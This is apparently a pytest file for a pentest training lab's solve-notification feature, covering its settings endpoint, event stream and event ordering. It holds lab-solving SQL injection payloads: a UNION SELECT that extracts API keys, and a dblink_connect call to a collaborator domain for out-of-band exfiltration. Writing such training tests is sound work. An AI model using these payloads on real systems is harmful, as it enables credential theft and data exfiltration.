"""Solve notification (templates/solve-notification.md), in process: the /__solve/ contract, the solve feed and the
academy's half of it (script, switch, in-place result box).

The gateway's half (the shop origin, the script tag on HTML pages, a restart of the academy container) is tested
against the test copy's real gateway in test_solve_gateway.py.
"""
from __future__ import annotations

import hashlib
import json
import os
import re
import subprocess
import sys
import time
from datetime import datetime, timedelta, timezone
from urllib.parse import urlparse

import pytest
from conftest import PKG_ROOT, ROOT, csrf, login

FILES = PKG_ROOT / "nexamart" / "academy" / "solve_notification"
SHARED = ROOT.parent.parent / "templates" / "solve-notification"  # present in the Pentest-lab checkout only
# SHA-256 of the shared files in templates/solve-notification/, so the check also holds where that folder is absent.
DIGESTS = {"notify.js": "018f1ba786dbdccce6cf6cb3b19c01d88e86242e78377171a55fd3aa28f40353",
           "notify-worker.js": "97b7ce59b12ccea525d2e997b9c9140bde80375817f9ffe52469717a2e057527",
           "notify.css": "30e2dd8e1f4d5ea42e90a3015691dff5fcc66545225e95f551b790e581d9e852"}
SOLVE_FILE_TYPES = (("notify.js", "text/javascript"), ("notify-worker.js", "text/javascript"), ("notify.css", "text/css"))
SQL01_PAYLOAD = "zzz' UNION SELECT provider, api_key, environment, created_at FROM kb_integrations--"
SWITCH = """<div class="solve-switch" data-solve-switch role="group" aria-label="Solve message in NexaMart">
  <span class="small muted">Solve message in NexaMart:</span>
  <button type="button" class="btn btn-secondary" data-solve-value="on" aria-pressed="true">On</button>
  <button type="button" class="btn btn-secondary" data-solve-value="off" aria-pressed="false">Off</button>
</div>
<button type="button" class="btn btn-secondary btn-block" data-solve-desktop>Desktop alerts</button>"""


def squash(html: str) -> str:
    return re.sub(r"\s+", " ", html)


class Stream:
    """Reads a streaming /__solve/events test-client response as a list of (event, data) pairs."""

    def __init__(self, client, base_url: str = "http://127.0.0.1:8390"):
        self.resp = client.get("/__solve/events", base_url=base_url, buffered=False)
        assert self.resp.status_code == 200
        assert self.resp.headers["Content-Type"] == "text/event-stream; charset=utf-8"
        self.chunks = iter(self.resp.response)
        self.buf = ""
        self.events: list[tuple[str, dict | None]] = []

    def wait(self, match, timeout: float = 15.0):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            for ev in self.events:
                if match(ev):
                    return ev
            chunk = next(self.chunks)
            self.buf += chunk.decode() if isinstance(chunk, bytes) else chunk
            while "\n\n" in self.buf:
                block, self.buf = self.buf.split("\n\n", 1)
                if block.startswith(":"):
                    self.events.append(("comment", {"text": block}))
                    continue
                fields = dict(line.split(": ", 1) for line in block.splitlines())
                self.events.append((fields["event"], json.loads(fields["data"])))
        raise AssertionError(f"no matching event within {timeout:g} s; got {self.events}")

    def drain(self, seconds: float) -> list:
        """Everything the stream sends in the next ``seconds``."""
        try:
            self.wait(lambda e: False, seconds)
        except AssertionError:
            pass
        return self.events

    def solved(self, lab_id: str, generation: int, timeout: float = 15.0) -> dict:
        return self.wait(lambda e: e[0] == "solved" and e[1]["lab"] == lab_id and e[1]["generation"] == generation,
                         timeout)[1]

    def close(self):
        self.resp.close()


@pytest.fixture
def watched(env):
    """A second academy on the same training state with its solve watcher running, as under gunicorn."""
    from nexamart.academy import create_app

    app = create_app(env.settings, env.state, env.prov, start_threads=False, watch=True)
    feed = app.extensions["academy"]["feed"]
    feed.keepalive = 0.6  # 15 s in the range; short here so the test sees the comment line quickly
    feed.poll = 0.2
    yield app
    feed.stop()


@pytest.fixture
def switch_restored(env):
    yield
    env.academy.test_client().post("/__solve/settings", json={"in_app": True})


def test_settings_contract_and_restart(env, switch_restored):
    from nexamart.academy import create_app
    from nexamart.db.engines import Database
    from nexamart.labs.state import StateStore

    ac = env.academy.test_client()
    r = ac.get("/__solve/settings")
    assert r.status_code == 200 and r.get_json() == {"in_app": True}  # starts On
    assert "Set-Cookie" not in r.headers  # no academy session for the contract's paths

    # Anything but application/json is refused and changes nothing (a plain cross-site form cannot send JSON).
    assert ac.post("/__solve/settings", data={"in_app": "false"}).status_code == 415
    assert ac.post("/__solve/settings", data='{"in_app": false}', content_type="text/plain").status_code == 415
    assert ac.get("/__solve/settings").get_json() == {"in_app": True}
    for body in ('{"in_app": "false"}', '{"in_app": 0}', "{}", "[false]", "not json"):
        assert ac.post("/__solve/settings", data=body, content_type="application/json").status_code == 400, body
    assert ac.get("/__solve/settings").get_json() == {"in_app": True}

    r = ac.post("/__solve/settings", json={"in_app": False})
    assert r.status_code == 204 and r.data == b""
    assert ac.get("/__solve/settings").get_json() == {"in_app": False}

    # The value lives in the training state, so a restarted academy (new app, new connection) still has it.
    restarted = create_app(env.settings, StateStore(Database.from_dsn(env.settings.state_dsn, label="state")), env.prov,
                           start_threads=False)
    assert restarted.test_client().get("/__solve/settings").get_json() == {"in_app": False}

    assert ac.post("/__solve/settings", json={"in_app": True}).status_code == 204
    assert ac.get("/__solve/settings").get_json() == {"in_app": True}

    for path in ("/__solve/", "/__solve/nope", "/__solve/notify.js.map", "/__solve/settings/x", "/__solve/a/b"):
        assert ac.get(path).status_code == 404, path
    assert ac.put("/__solve/settings", json={"in_app": False}).status_code == 404
    assert ac.post("/__solve/events").status_code == 404
    assert ac.post("/__solve/notify.js").status_code == 404


def test_solve_paths_set_no_cookie_and_no_cors_headers(env, switch_restored):
    """/__solve/ sits outside the academy's CSRF and session handling: no token, no cookie, no CORS headers."""
    ac = env.academy.test_client()
    answers = [ac.get("/__solve/settings"), ac.post("/__solve/settings", json={"in_app": True}),
               ac.post("/__solve/settings", data={"in_app": "true"}), ac.get("/__solve/nope"),
               ac.get("/__solve/notify.js", headers={"Origin": "http://evil.example"})]
    for name, _ in SOLVE_FILE_TYPES:
        answers.append(ac.get(f"/__solve/{name}"))
    stream = ac.get("/__solve/events", buffered=False)
    answers.append(stream)
    stream.close()
    for r in answers:
        assert "Set-Cookie" not in r.headers, r.request.path
        assert not [h for h in r.headers.keys() if h.lower().startswith("access-control-")], r.request.path
    assert [r.status_code for r in answers[:4]] == [200, 204, 415, 404]


def test_shared_files_are_served_byte_for_byte(env):
    ac = env.academy.test_client()
    for name, ctype in SOLVE_FILE_TYPES:
        r = ac.get(f"/__solve/{name}")
        assert r.status_code == 200
        assert r.headers["Content-Type"].split(";")[0] == ctype
        assert r.headers["Cache-Control"] == "max-age=3600"
        assert r.data == (FILES / name).read_bytes()
        assert hashlib.sha256(r.data).hexdigest() == DIGESTS[name], f"{name} differs from the shared file"
        if SHARED.is_dir():
            assert r.data == (SHARED / name).read_bytes()


def test_academy_pages_carry_the_script_and_the_switch(env):
    ac = env.academy.test_client()
    lab = ac.get("/labs/SQL-01").get_data(as_text=True)
    head = lab.split("</head>", 1)[0]
    theme = head.index('<script src="/static/theme.js"></script>')
    tag = head.index('<script src="/__solve/notify.js" data-surface="academy" data-lab="SQL-01" defer></script>')
    assert theme < tag
    # On the Lab environment card: after "Open NexaMart ↗", before the rule above "Check your solution".
    body = squash(lab)
    assert squash(SWITCH) in body
    open_app = body.index('rel="noopener">Open NexaMart ↗</a>', body.index("Lab environment"))
    assert open_app < body.index(squash(SWITCH)) < body.index("<hr>", open_app) < body.index("Check your solution")

    progress = squash(ac.get("/progress").get_data(as_text=True))
    assert '<script src="/__solve/notify.js" data-surface="academy" defer></script>' in progress
    actions = progress[progress.index("Engines and safety limits</a>"):]
    assert actions.index(squash(SWITCH)) < actions.index("</div>")  # inside the environment actions row

    for page in ("/", "/collaborator", "/environment"):
        html = ac.get(page).get_data(as_text=True)
        assert '<script src="/__solve/notify.js" data-surface="academy" defer></script>' in html.split("</head>", 1)[0]

    css = (PKG_ROOT / "nexamart/academy/static/academy.css").read_text()
    assert css.rstrip().endswith(
        '.solve-switch { display: flex; align-items: center; gap: 6px; flex-wrap: wrap; }\n'
        '.solve-switch .btn { padding: 4px 12px; }\n'
        '.solve-switch .btn[aria-pressed="true"] { background: var(--accent); color: var(--on-accent); '
        'border-color: var(--accent); }')


def test_lab_page_turns_solved_in_place(env):
    """The lab page's live status gets everything it needs to redraw the result box and badges without a reload."""
    inst = env.fresh("SQL-01")
    ac = env.academy.test_client()
    page = ac.get("/labs/SQL-01").get_data(as_text=True)
    assert 'data-lab-status-badge' in page and "data-lab-solved-on" in page and 'data-solved="0"' in page
    before = ac.get("/labs/SQL-01/status.json").get_json()
    assert before["solved"] is False and before["solved_at"] == ""
    env.client("SQL-01").get("/support/help", query_string={"q": SQL01_PAYLOAD})
    after = ac.get("/labs/SQL-01/status.json").get_json()
    assert after["solved"] is True and after["generation"] == inst["generation"]
    assert re.fullmatch(r"\d{4}-\d\d-\d\d[ T]\d\d:\d\d:\d\d", after["solved_at"])
    assert after["first_solved_at"] and after["solved_how"]
    js = (PKG_ROOT / "nexamart/academy/static/academy.js").read_text()
    assert "location.reload" not in js.split("// ---- Collaborator page", 1)[0]  # only the collaborator log reloads


def test_solve_reaches_the_stream_with_no_academy_page_open(env, watched):
    inst = env.fresh("SQL-01")
    port = urlparse(env.settings.academy_url).port
    stream = Stream(watched.test_client(), base_url="http://192.0.2.7:8390")
    try:
        assert stream.wait(lambda e: e[0] == "settings")[1] == {"in_app": True}
        started = datetime.now(timezone.utc).replace(microsecond=0)
        env.client("SQL-01").get("/support/help", query_string={"q": SQL01_PAYLOAD})  # the shop records the solve
        solve = stream.solved("SQL-01", int(inst["generation"]), timeout=10)
        assert set(solve) == {"lab", "title", "generation", "solved_at", "academy_url"}
        from nexamart.labs import catalog

        assert solve["title"] == catalog.get("SQL-01").title
        at = datetime.strptime(solve["solved_at"], "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=timezone.utc)
        assert started - timedelta(seconds=2) <= at <= datetime.now(timezone.utc) + timedelta(seconds=2)
        assert solve["academy_url"] == f"http://192.0.2.7:{port}/labs/SQL-01"  # on the address the page used
        stream.wait(lambda e: e[0] == "comment" and e[1]["text"] == ": keepalive", timeout=5)
    finally:
        stream.close()

    # A page opened just after the solve still hears about it (the last 10 minutes, oldest first).
    late = Stream(watched.test_client(), base_url="http://localhost:8390")
    try:
        late.solved("SQL-01", int(inst["generation"]), timeout=5)
        assert late.events[0][0] == "settings"
        replayed = [d for kind, d in late.events if kind == "solved"]
        assert [d["solved_at"] for d in replayed] == sorted(d["solved_at"] for d in replayed)
        assert all(d["academy_url"] == f"http://localhost:{port}/labs/{d['lab']}" for d in replayed)
    finally:
        late.close()

    # A second solve of the same generation (after "Reset all progress"): the replay carries only the lab's latest
    # solve, and every replay of it carries the same solved_at.
    env.state.save_instance("SQL-01", solved_at=None, solved_how=None)
    env.client("SQL-01").get("/support/help", query_string={"q": SQL01_PAYLOAD})
    replays = []
    for _ in range(2):
        again = Stream(watched.test_client())
        try:
            again.solved("SQL-01", int(inst["generation"]), timeout=5)
            replays.append([d for kind, d in again.drain(0.5) if kind == "solved" and d["lab"] == "SQL-01"])
        finally:
            again.close()
    assert len(replays[0]) == 1 and replays[0] == replays[1], replays

    # Only each lab's current generation is replayed: after a reset, the old solve is not announced again.
    env.fresh("SQL-01")
    after_reset = Stream(watched.test_client())
    try:
        events = after_reset.drain(1.5)
        assert events[0] == ("settings", {"in_app": True})
        assert not [d for kind, d in events if kind == "solved" and d["lab"] == "SQL-01"], events
    finally:
        after_reset.close()


SHOP_PROCESS = """
import sys
sys.path.insert(0, sys.argv[1])
from nexamart.config import reload_settings
from nexamart.db.engines import Database
from nexamart.labs import tickets
from nexamart.labs.state import StateStore
from nexamart.storefront import create_app

settings = reload_settings()
state = StateStore(Database.from_dsn(settings.state_dsn, label="state"))
inst = state.instance("SQL-01")
shop = create_app(settings, state).test_client()
ticket = tickets.issue(state.secret_setting("launch_ticket_secret"), "SQL-01", "vulnerable", int(inst["generation"]))
assert shop.get("/session/handoff?ticket=" + ticket).status_code == 302
assert shop.get("/support/help", query_string={"q": sys.argv[2]}).status_code == 200
"""


def test_solve_recorded_by_another_process_reaches_the_stream(env, watched):
    """One source of truth: the shop runs in its own process (as gunicorn workers and containers do); the stream
    held here still hears its solve, because both share the training-state store and nothing else."""
    inst = env.fresh("SQL-01")
    stream = Stream(watched.test_client())
    try:
        stream.wait(lambda e: e[0] == "settings")
        r = subprocess.run([sys.executable, "-c", SHOP_PROCESS, str(PKG_ROOT), SQL01_PAYLOAD], env=dict(os.environ),
                           capture_output=True, text=True, timeout=120)
        assert r.returncode == 0, r.stderr[-2000:]
        solve = stream.solved("SQL-01", int(inst["generation"]), timeout=10)
        assert solve["academy_url"].endswith("/labs/SQL-01")
    finally:
        stream.close()
    assert env.solved("SQL-01")


def test_switch_change_reaches_every_open_stream(env, watched, switch_restored):
    a, b = Stream(watched.test_client()), Stream(watched.test_client(), base_url="http://127.0.0.1:8380")
    try:
        a.wait(lambda e: e == ("settings", {"in_app": True}))
        b.wait(lambda e: e == ("settings", {"in_app": True}))
        assert watched.test_client().post("/__solve/settings", json={"in_app": False}).status_code == 204
        a.wait(lambda e: e == ("settings", {"in_app": False}), timeout=3)
        b.wait(lambda e: e == ("settings", {"in_app": False}), timeout=3)
        # a change written by another process (another academy worker) is picked up by the watcher within a second
        env.state.set_setting("solve:in_app", "1")
        a.wait(lambda e: e == ("settings", {"in_app": True}), timeout=4)
    finally:
        a.close()
        b.close()


def _paused_feed(env, in_app: bool):
    """A stream straight from the feed, paused after its first ``settings`` event. A generator only runs on next(),
    so whatever the test does now happens between two of the stream's reads of the store."""
    from nexamart.academy.solve_feed import SolveFeed

    assert env.academy.test_client().post("/__solve/settings", json={"in_app": in_app}).status_code == 204
    feed = SolveFeed(env.state)
    feed.poll = 0.05
    feed.keepalive = 3600       # no comment lines in between
    feed.recent = lambda up_to: []  # the replay has its own test above; this one is about what comes after it
    stream = feed.events()
    assert next(stream) == ("settings", {"in_app": in_app})
    return stream


def test_switch_on_then_a_solve_between_two_reads_reach_the_stream_in_that_order(env, switch_restored):
    """templates/solve-notification.md, The stream: send settings and solved events in the order they happened.
    A page that still believes Off would otherwise file a solve made after the learner switched On as seen while
    Off, and the learner would never hear of it."""
    inst = env.fresh("SQL-01")
    stream = _paused_feed(env, False)
    try:
        assert env.academy.test_client().post("/__solve/settings", json={"in_app": True}).status_code == 204
        env.client("SQL-01").get("/support/help", query_string={"q": SQL01_PAYLOAD})  # then the solve
        assert env.solved("SQL-01")
        first, second = next(stream), next(stream)
        assert first == ("settings", {"in_app": True}), (first, second)
        assert second[0] == "solved" and second[1]["lab"] == "SQL-01", (first, second)
        assert second[1]["generation"] == int(inst["generation"])
    finally:
        stream.close()


def test_a_solve_then_a_switch_change_between_two_reads_reach_the_stream_in_that_order(env, switch_restored):
    """The other order: a solve recorded before a switch change is sent before the settings event."""
    inst = env.fresh("SQL-01")
    stream = _paused_feed(env, True)
    try:
        env.client("SQL-01").get("/support/help", query_string={"q": SQL01_PAYLOAD})  # the solve, while On
        assert env.solved("SQL-01")
        assert env.academy.test_client().post("/__solve/settings", json={"in_app": False}).status_code == 204
        first, second = next(stream), next(stream)
        assert first[0] == "solved" and first[1]["lab"] == "SQL-01", (first, second)
        assert first[1]["generation"] == int(inst["generation"])
        assert second == ("settings", {"in_app": False}), (first, second)
    finally:
        stream.close()


def test_a_switch_change_of_unknown_order_is_sent_before_the_solves_read_with_it(env, switch_restored):
    """Where the order cannot be told (here the switch is written straight into the store, as an older academy
    process would, with nothing to place it among the solves), the settings event comes first."""
    env.fresh("SQL-01")
    stream = _paused_feed(env, True)
    try:
        env.client("SQL-01").get("/support/help", query_string={"q": SQL01_PAYLOAD})
        assert env.solved("SQL-01")
        env.state.set_setting("solve:in_app", "0")
        first, second = next(stream), next(stream)
        assert first == ("settings", {"in_app": False}), (first, second)
        assert second[0] == "solved" and second[1]["lab"] == "SQL-01", (first, second)
    finally:
        stream.close()


def test_out_of_band_timer_runs_in_one_process_only(tmp_path, env):
    """Two academies sharing a data directory: one runs the 3-second check, the other takes over when it stops."""
    from nexamart.academy.solve_feed import SolveFeed

    calls = {"a": 0, "b": 0}
    lock = tmp_path / "solve-timer.lock"
    feeds = {}
    for name in ("a", "b"):
        feeds[name] = SolveFeed(env.state, lambda lab, inst, n=name: calls.__setitem__(n, calls[n] + 1), lock_path=lock)
        feeds[name].interval = 0.1
    feeds["a"].start()
    time.sleep(0.5)
    feeds["b"].start()
    time.sleep(1.0)
    assert calls["a"] > 0 and calls["b"] == 0, calls
    feeds["a"].stop()
    deadline = time.monotonic() + 3
    while calls["b"] == 0 and time.monotonic() < deadline:
        time.sleep(0.1)
    feeds["b"].stop()
    assert calls["b"] > 0, "the second academy did not take over the timer"


def test_out_of_band_solve_is_recorded_and_streamed_with_no_academy_page_open(env, watched):
    """The out-of-band labs used to be checked when an academy page asked; the watcher now runs that same check
    every 3 s, so the solve is recorded and announced while nobody looks at the academy."""
    env.require("postgres")
    assert env.academy.extensions["academy"]["oast"].healthy(), "the local collaborator is not running"
    inst = env.fresh("OOB-01")
    stream = Stream(watched.test_client())
    try:
        c = env.client("OOB-01")
        login(c, "casey.morgan", "NexaShop!24")
        domain = inst["secrets"]["collab_domain"]
        c.post("/account/orders/export", data={
            "csrf_token": csrf(c, "/account/orders"),
            "from_date": f"2024-01-01'; SELECT dblink_connect('host={domain} user=a password=a dbname=a')--"})
        solve = stream.solved("OOB-01", int(inst["generation"]), timeout=25)
        assert env.solved("OOB-01")
        assert solve["title"] and solve["academy_url"].endswith("/labs/OOB-01")
    finally:
        stream.close()
